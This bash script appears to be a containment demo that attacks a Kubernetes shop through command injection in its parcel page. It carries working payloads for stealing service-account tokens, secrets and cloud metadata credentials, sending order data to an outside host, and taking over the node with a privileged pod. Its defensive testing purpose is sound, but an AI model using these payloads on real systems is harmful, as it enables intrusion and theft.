#!/usr/bin/env bash
# The attacks. All of them go through the hole in the shop's parcel page, as a real attacker would.

# hack: runs the shell command from standard input inside a shop pod and prints its output
hack() {
  curl -sS --max-time 60 -G "$SHOP/parcel" --data-urlencode "number=1; $(cat) #" 2>&1 && return
  # No answer at all: ask Kubernetes whether it stopped one of the containers
  for _ in {1..20}; do
    k get pods -l app=shop -o jsonpath='{.items[*].status.containerStatuses[0].lastState.terminated.reason}' | grep OOMKilled && return
    sleep 1
  done
}

# attack <name> <text that proves it worked> <text that shows it was blocked>  (the command comes from standard input)
# Python repeats the failing line in its errors, so the proof must not be part of the Python code.
# Compares the result with $EXPECT and adds it to $RESULTS. Any other answer fails the demo.
attack() {
  local name=$1 worked=$2 blocked=$3 answer result
  answer=$(hack)
  if grep -qE "$worked" <<<"$answer"; then result=worked
  elif grep -qE "$blocked" <<<"$answer"; then result=blocked
  else result=unclear; fi
  printf '%-8s %-45s %s\n' "$result" "$name" "$(grep -oE "$worked|$blocked" <<<"$answer" | head -1)"
  echo "$name;$result" >>"$RESULTS"
  [ "$result" = "$EXPECT" ] || fail "expected: $EXPECT, but the answer was: $answer"
}

# Talks to Kubernetes with the pod's own token, or with $TOKEN
KUBERNETES='
import json, os, ssl, time, urllib.request
token = os.environ.get("TOKEN") or open("/var/run/secrets/kubernetes.io/serviceaccount/token").read()
def api(path, body=None):
    request = urllib.request.Request("https://kubernetes.default.svc/api/v1/namespaces/shop/" + path, body and json.dumps(body).encode(),
                                     {"Authorization": "Bearer " + token, "Content-Type": "application/json"})
    return urllib.request.urlopen(request, timeout=5, context=ssl._create_unverified_context()).read().decode()
'
READ_SECRETS="python3 -c '${KUBERNETES}print(api(\"secrets\"))'"

attacks() {
  attack "Read another team's database" "Employee One" "timeout expired" <<'EOF'
python3 -c 'import psycopg; print(psycopg.connect("host=db.payroll user=postgres connect_timeout=5").execute("SELECT * FROM salaries").fetchall())'
EOF
  attack "Steal the node's cloud identity" "stand-in-for-the-node-identity" "timed out" <<'EOF'
wget -T 5 -qO- --header "Metadata: true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://vault.azure.net"
EOF
  attack "Download from the internet" "<title>Example Domain" "timed out" <<'EOF'
wget -T 5 -qO- https://example.com
EOF
  attack "Send customer data to the attacker" "thanks for the data" "timed out" <<EOF
python3 -c '
import psycopg, urllib.request
password = open("/run/secrets/shop/db-password").read().strip()
rows = psycopg.connect(host="db", user="shop", password=password).execute("SELECT * FROM orders LIMIT 2").fetchall()
print(urllib.request.urlopen("http://$OUTSIDE/", str(rows).encode(), timeout=5).read().decode())'
EOF
  attack "Read the pod's Kubernetes token" "eyJ[A-Za-z0-9]{10}" "No such file or directory" <<'EOF'
cat /var/run/secrets/kubernetes.io/serviceaccount/token
EOF
  attack "Read all secrets of the shop" '"api-key"' "No such file or directory" <<<"$READ_SECRETS"
  attack "Take over the node with a privileged pod" "kubelet-client-current.pem" "No such file or directory" <<EOF
python3 -c '$KUBERNETES
api("pods", {"metadata": {"name": "rogue"}, "spec": {"restartPolicy": "Never",
  "volumes": [{"name": "node", "hostPath": {"path": "/"}}],
  "containers": [{"name": "rogue", "image": "contain-shop:demo", "command": ["ls", "/node/var/lib/kubelet/pki"],
    "securityContext": {"privileged": True}, "volumeMounts": [{"name": "node", "mountPath": "/node"}]}]}})
for _ in range(30):
    time.sleep(1)
    if json.loads(api("pods/rogue"))["status"]["phase"] == "Succeeded": break
print(api("pods/rogue/log"))'
EOF
  attack "Change the shop's code" "backdoor" "Permission denied" <<'EOF'
echo "# backdoor" >> /app/shop.py; tail -n 1 /app/shop.py
EOF
  attack "Save a tool in the pod" "tool saved" "Read-only file system" <<'EOF'
echo tool > /tmp/tool && echo tool saved
EOF
  attack "Listen to network traffic" "listening" "Operation not permitted" <<'EOF'
python3 -c 'import socket; socket.socket(socket.AF_PACKET, socket.SOCK_RAW, 3)' && echo listening
EOF
  # 425 is io_uring_setup, a part of the kernel often used to break out of containers
  attack "Use a risky kernel feature (io_uring)" "ring ready" "Operation not permitted" <<'EOF'
python3 -c '
import ctypes, os
libc = ctypes.CDLL(None, use_errno=True)
ring = libc.syscall(425, 1, ctypes.create_string_buffer(120))
print("ring ready" if ring >= 0 else os.strerror(ctypes.get_errno()))'
EOF
  attack "Use up the node's memory" "took 600 MB" "OOMKilled" <<'EOF'
python3 -c 'taken = b"x" * (600 << 20)' && echo took 600 MB
EOF
  ready # Kubernetes restarts a stopped container
}

# The shop needs its own database and names, so containment leaves these two open
leftovers() {
  attack "Read the shop's own orders" "Customer One" "timeout expired" <<'EOF'
python3 -c '
import psycopg
password = open("/run/secrets/shop/db-password").read().strip()
print(psycopg.connect(host="db", user="shop", password=password).execute("SELECT * FROM orders LIMIT 2").fetchall())'
EOF
  attack "Look up names on the internet (DNS)" "Name:.*example.com" "timed out" <<'EOF'
nslookup example.com
EOF
}
